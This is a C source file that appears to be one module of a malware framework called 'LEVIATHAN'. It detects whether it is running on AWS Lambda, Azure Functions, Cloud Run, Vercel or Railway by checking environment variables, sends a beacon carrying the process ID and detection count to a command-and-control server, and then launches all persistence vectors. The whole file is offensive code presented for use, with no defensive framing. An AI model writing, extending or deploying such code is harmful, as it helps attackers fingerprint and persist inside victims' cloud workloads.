/*
 * LEVIATHAN — SERVERLESS HIJACK (Tier 7, Cloud/K8s)
 * Detects whether we're running inside a serverless execution context
 * (lambda, cloud-run, azure functions) by inspecting the process
 * parentage and known environment-variable tells. Reports the
 * detection result to C2 so the operator can pivot to the trigger
 * oncall pattern.
 */

#include "../include/roles.h"

static const char *g_serverless_tells[] = {
    "AWS_EXECUTION_ENV",         /* AWS Lambda */
    "LAMBDA_TASK_ROOT",
    "FUNCTIONS_WORKER_RUNTIME",   /* Azure Functions */
    "FUNCTIONS_EXTENSION_VERSION",
    "_HX_PROCESS_REV",            /* Azure Functions v2 */
    "K_SERVICE",                 /* Google Cloud Run */
    "K_REVISION",
    "K_CONFIGURATION",
    "VERCEL_URL",
    "RAILWAY_PROJECT_ID",
    NULL
};

void lv_role_serverless_hijack(void) {
    u32 hits = 0;
    for (u32 i = 0; g_serverless_tells[i]; i++) {
        char probe[2] = { 0 };
        if (GetEnvironmentVariableA(g_serverless_tells[i], probe, sizeof(probe)) > 0 ||
            GetLastError() == ERROR_INSUFFICIENT_BUFFER) {
            hits++;
        }
    }

    u8 note[32];
    u32 p = 0;
    *(u32 *)(note + p) = 0x534C484A;       /* "SLHJ" */
    p += 4;
    *(u32 *)(note + p) = hits;
    p += 4;
    *(u32 *)(note + p) = GetCurrentProcessId();
    p += 4;
    *(u64 *)(note + p) = GetTickCount64();
    p += 8;

    lv_c2_send(note, p);

    /* If we are inside a serverless runtime, invite the devourer to
     * run all persistence vectors — the lambda may be seconds from
     * being reclaimed. */
    if (hits > 0) {
        lv_devourer_run_all_vectors();
    }
}
